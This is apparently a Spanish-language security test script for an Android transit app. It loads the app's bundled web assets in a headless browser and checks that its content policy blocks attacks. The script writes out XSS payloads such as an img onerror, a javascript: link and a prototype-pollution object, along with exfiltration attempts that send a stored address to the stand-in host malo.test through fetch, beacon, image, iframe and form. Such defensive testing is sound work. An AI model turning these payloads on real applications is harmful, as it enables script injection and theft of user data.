"""Ataca la app tal como viene dentro del APK. Uso: python tests/seguridad.py Anden.apk
Sirve los archivos del APK en su dominio, con las cabeceras de Cliente.java, e intenta inyectar código y sacar datos."""
import json, re, sys, zipfile
from pathlib import Path
from playwright.sync_api import sync_playwright
Z = zipfile.ZipFile(sys.argv[1]); BASE = 'https://appassets.androidplatform.net/'; fallas = []
dexs = Z.read('classes.dex').decode('latin-1'); java = (Path(__file__).parent.parent / 'android/java/mx/anden/app/Cliente.java').read_text(encoding='utf-8')
CAB = {k: v for k, v in re.findall(r'h\.put\("([^"]+)", "([^"]+)"\)', java) if v in dexs}   # solo las que de verdad están en el APK
TIPO = {'html': 'text/html', 'js': 'text/javascript', 'css': 'text/css', 'json': 'application/json', 'webp': 'image/webp'}
def ok(que, si, extra=''):
    print(('  bien  ' if si else '  FALLA ') + que, str(extra)[:160] if not si else ''); si or fallas.append(que)
print('cabeceras de seguridad en el APK:', len(CAB))
with sync_playwright() as p:
    b = p.chromium.launch(); fuera = []
    def abrir(cierres=None, guardado=None, **k):
        c = b.new_context(viewport={'width': 390, 'height': 844}, **k); g = c.new_page(); g.err = []; g.on('pageerror', lambda e: g.err.append(str(e)))
        c.add_init_script("window.ordenes=[];window.prompt=(a,b)=>{ordenes.push(b);return b==='oscuro'?'0':b==='margenes'?'60,0,48,0':''};" + ''.join(f"localStorage.setItem({json.dumps(q)},{json.dumps(v)});" for q, v in (guardado or {}).items()))
        def sirve(r):
            u = r.request.url
            if not u.startswith(BASE): fuera.append(u); return r.fulfill(status=200, body='ok', headers={'access-control-allow-origin': '*'})
            n = u[len(BASE):].split('?')[0].split('#')[0] or 'index.html'
            if n == 'cierres.json' and cierres is not None: return r.fulfill(body=cierres, headers={'content-type': 'application/json', **CAB})
            try: r.fulfill(body=Z.read('assets/www/' + n), headers={'content-type': TIPO[n.rsplit('.', 1)[-1]], **CAB})
            except KeyError: r.fulfill(status=404)
        c.route('**/*', sirve); g.goto(BASE + 'index.html'); g.wait_for_selector('.cabeza'); g.wait_for_timeout(150); return g

    print('La app funciona con sus defensas'); g = abrir()
    for k, t in (('origen', 'panti'), ('destino', 'universidad')): g.click(f'.parada.{k}'); g.fill('#buscar-estacion', t); g.keyboard.press('Enter'); g.wait_for_selector('.selector', state='detached')
    g.click('.boton.amarillo'); g.wait_for_selector('.opciones'); ok('calcula rutas', '41 min' in g.inner_text('.opciones')); g.click('text=Ver mapa'); g.wait_for_timeout(500)
    ok('el mapa se dibuja', g.locator('.marcado').count() == 3 and g.evaluate("getComputedStyle(document.querySelector('.marcado')).transform") != 'none'); ok('tipografía propia', g.evaluate("document.fonts.check('700 16px \"Fira Sans\"')")); ok('sin errores', not g.err, g.err)
    g.evaluate('andenAtras()'); g.wait_for_selector('.app.en-inicio'); g.click('.parada.origen'); g.evaluate('andenAtras()'); g.wait_for_timeout(100); ok('botón atrás', g.locator('.selector').count() == 0); g.evaluate('andenAtras()'); ok('atrás en inicio sale', g.evaluate('ordenes[ordenes.length-1]') == 'salir')

    g = abrir(); ok('la imagen de fondo carga', g.evaluate("document.querySelector('.escena img').decode().then(()=>true,()=>false)")); ok('deja libres las barras de Android', g.evaluate("getComputedStyle(document.querySelector('.app')).paddingTop") == '60px')
    g.evaluate('andenMargenes(0,48,0,80)'); ok('y se reacomoda al girar', g.evaluate("getComputedStyle(document.querySelector('.app')).padding.split(' ')[0]") == '0px' and g.evaluate("getComputedStyle(document.querySelector('.app')).paddingLeft") == '80px')

    print('Código inyectado'); g = abrir()
    prueba = lambda js: g.evaluate('(js)=>{window.__x=0;try{(0,Function)}catch{};' + js + ";return new Promise(r=>setTimeout(()=>r(window.__x),250))}", '')
    ok('script en línea no corre', not prueba("try{const s=document.createElement('script');s.textContent='window.__x=1';document.body.append(s)}catch{}"))
    ok('onerror en una imagen no corre', not prueba("try{const d=document.createElement('div');d.innerHTML='<img src=x onerror=\"window.__x=1\">';document.body.append(d)}catch{}"))
    ok('script de otro sitio no carga', not prueba("try{const s=document.createElement('script');s.src='https://malo.test/a.js';s.onload=()=>window.__x=1;document.body.append(s)}catch{}"))
    ok('enlace javascript: no corre', not prueba("try{const a=document.createElement('a');a.href='javascript:window.__x=1';document.body.append(a);a.click()}catch{}"))

    print('Sacar datos'); fuera.clear()
    g.evaluate("""async()=>{const d=encodeURIComponent('casa=coyoacan');try{await fetch('https://malo.test/f?'+d)}catch{};try{navigator.sendBeacon('https://malo.test/b',d)}catch{}
      try{new Image().src='https://malo.test/i?'+d}catch{};try{const f=document.createElement('iframe');f.src='https://malo.test/m?'+d;document.body.append(f)}catch{}
      try{const l=document.createElement('link');l.rel='stylesheet';l.href='https://malo.test/c.css';document.head.append(l)}catch{}
      try{const o=document.createElement('form');o.action='https://malo.test/p';o.method='post';o.target='x';const f=document.createElement('iframe');f.name='x';document.body.append(f,o);o.submit()}catch{}
      await new Promise(r=>setTimeout(r,400))}"""); ok('ninguna petición sale de la app', not fuera, sorted({u.split('?')[0] for u in fuera}))

    print('Lista de cierres maliciosa'); malo = '<img src=x onerror=window.__x=1>'
    casos = {'textos con código': {'avisos': [{'titulo': malo, 'texto': malo, 'fuente': malo, 'url': 'https://a.test', 'linea': malo}]}, 'enlace javascript:': {'avisos': [{'titulo': 'a', 'texto': 'b', 'url': 'javascript:window.__x=1'}]},
             'tipos equivocados': {'actualizado': {'a': 1}, 'avisos': [{'titulo': 'a', 'texto': {'x': 1}, 'fuente': [1], 'url': {'y': 1}, 'linea': {'z': 1}}], 'estaciones': [{'nombre': {'a': 1}}], 'tramos': [{'linea': {}, 'de': [], 'a': 5}]},
             'lista gigante': {'avisos': [{'titulo': f'aviso {i}', 'texto': 'x' * 5000} for i in range(5000)]}}
    for n, c in casos.items():
        g = abrir(json.dumps(c)); g.click('.barra a[href="#avisos"]'); g.wait_for_timeout(300)
        ok(n, g.locator('.por-linea li').count() == 12 and not g.evaluate('window.__x') and not g.locator('a[href^="javascript"]').count() and g.locator('.avisos li').count() <= 50 and not g.err, (g.err, g.locator('.avisos li').count()))

    print('Datos guardados maliciosos'); g = abrir(guardado={k: json.dumps({'__proto__': {'x': 1}, 'origen': malo, 'casa': malo, 'tema': malo, 'letra': 1e9}) for k in ('anden-favs', 'anden-viaje', 'anden-lugares', 'anden-ajustes', 'anden-estaciones', 'anden-recientes')})
    ok('no rompen la app ni contaminan objetos', g.locator('.enorme').count() == 1 and g.evaluate('({}).x===undefined') and not g.err, g.err)
    g = abrir(guardado={'anden-lugares': json.dumps({'casa': 'coyoacan'}), 'anden-favs': json.dumps([['pantitlan', 'universidad']])}); g.click('.barra a[href="#perfil"]'); g.wait_for_selector('.app.en-perfil'); q = g.locator('text=Borrar todos mis datos')
    if q.count(): q.click(); antes = g.evaluate("localStorage.getItem('anden-lugares')"); g.click('text=Toca otra vez'); g.wait_for_timeout(80); ok('borrar todos los datos pide confirmar y limpia', 'coyoacan' in antes and 'coyoacan' not in g.evaluate('JSON.stringify(localStorage)') and 'pantitlan' not in g.evaluate('JSON.stringify(localStorage)'))
    else: ok('existe borrar todos los datos', False)
    b.close()
print('\nFALLAS:', fallas or 'ninguna'); sys.exit(bool(fallas))
